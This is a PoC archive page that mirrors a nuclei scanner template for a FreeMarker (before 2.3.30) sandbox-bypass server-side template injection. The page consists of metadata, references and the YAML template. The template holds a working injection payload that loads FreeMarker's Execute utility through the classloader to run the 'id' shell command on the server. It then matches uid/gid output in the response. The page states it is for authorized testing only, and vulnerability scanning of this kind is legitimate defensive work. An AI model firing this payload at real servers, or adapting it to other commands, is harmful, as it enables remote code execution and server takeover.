---
title: 'freemarker-sandbox-bypass-ssti: Freemarker < 2.3.30 Sandbox Bypass - Server Side Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Freemarker
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/freemarker-sandbox-bypass-ssti.yaml
biupoc_url: https://poc.biu.life/ti/Ohx_jpDfPq_jGEdWNvqdvnXDU9jncbDoTUIs7Dg7hr0EQ8tlMY4tmWOS3Y38ZVFsRyT_opoUGGTfPt1UFy3pb47he167NrtpkpM5o-pIT0TckTg_-3PmkH_zmjwSQwhfMtIB64xdgjyNSfUM
references:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#freemarker---sandbox-bypass
- https://pentest-tools.com/vulnerabilities-exploits/freemarker-2330-sandbox-bypass-server-side-template-injection_26564
- https://www.synacktiv.com/en/publications/exploiting-cve-2021-25770-a-server-side-template-injection-in-youtrack
- https://medium.com/@armaanpathan/breaking-the-barrier-remote-code-execution-via-ssti-in-freemarker-template-engine-9797079752ac
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://github.com/mbadanoiu/CVE-2023-49964
- https://sebsrt.xyz/blog/CVE-2024-48962-ofbiz-ssti
- https://ackcent.com/in-depth-freemarker-template-injection/
- https://portswigger.net/research/server-side-template-injection
- https://www.synack.com/exploits-explained/exploits-explained-discovering-a-server-side-template-injection-vuln-in-freemarker/
---

# freemarker-sandbox-bypass-ssti: Freemarker < 2.3.30 Sandbox Bypass - Server Side Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ohx_jpDfPq_jGEdWNvqdvnXDU9jncbDoTUIs7Dg7hr0EQ8tlMY4tmWOS3Y38ZVFsRyT_opoUGGTfPt1UFy3pb47he167NrtpkpM5o-pIT0TckTg_-3PmkH_zmjwSQwhfMtIB64xdgjyNSfUM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Freemarker
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache FreeMarker™ is a template engine: a Java library to generate text output (HTML web pages, e-mails, configuration files, source code, etc.) based on templates and changing data.

## PoC

```yaml
id: freemarker-sandbox-bypass-ssti

info:
  name: Freemarker < 2.3.30 Sandbox Bypass - Server Side Template Injection
  author: ritikchaddha
  severity: high
  description: |
    Apache FreeMarker™ is a template engine: a Java library to generate text output (HTML web pages, e-mails, configuration files, source code, etc.) based on templates and changing data.
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#freemarker---sandbox-bypass
  metadata:
    verified: true
  tags: ssti,dast,freemarker,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "<#assign%20classloader=article.class.protectionDomain.classLoader><#assign%20owc=classloader.loadClass(%22freemarker.template.ObjectWrapper%22)><#assign%20dwf=owc.getField(%22DEFAULT_WRAPPER%22).get(null)><#assign%20ec=classloader.loadClass(%22freemarker.template.utility.Execute%22)>${dwf.newInstance(ec,null)(%22id%22)}"

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: regex
        part: body
        regex:
          - "uid=[0-9]+.*gid=[0-9]+.*"
# digest: 4a0a00473045022100ac8c10f30a5cdc7e823e21020c162e3905bb3224dc545e42d0af472fe3b9cc3802204b4d959cdab058adf6963fdb8f84eeb01e420b56b927cd2f3a6b9041ec60a4cd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_freemarker-sandbox-bypass-ssti-freemarker-2-3-30-sandbox-bypass-server-side-template-injec.yaml`](../../pocs/2025/2025_freemarker-sandbox-bypass-ssti-freemarker-2-3-30-sandbox-bypass-server-side-template-injec.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/freemarker-sandbox-bypass-ssti.yaml
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#freemarker---sandbox-bypass
- https://pentest-tools.com/vulnerabilities-exploits/freemarker-2330-sandbox-bypass-server-side-template-injection_26564
- https://www.synacktiv.com/en/publications/exploiting-cve-2021-25770-a-server-side-template-injection-in-youtrack
- https://medium.com/@armaanpathan/breaking-the-barrier-remote-code-execution-via-ssti-in-freemarker-template-engine-9797079752ac
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://github.com/mbadanoiu/CVE-2023-49964
- https://sebsrt.xyz/blog/CVE-2024-48962-ofbiz-ssti
- https://ackcent.com/in-depth-freemarker-template-injection/
- https://portswigger.net/research/server-side-template-injection
- https://www.synack.com/exploits-explained/exploits-explained-discovering-a-server-side-template-injection-vuln-in-freemarker/
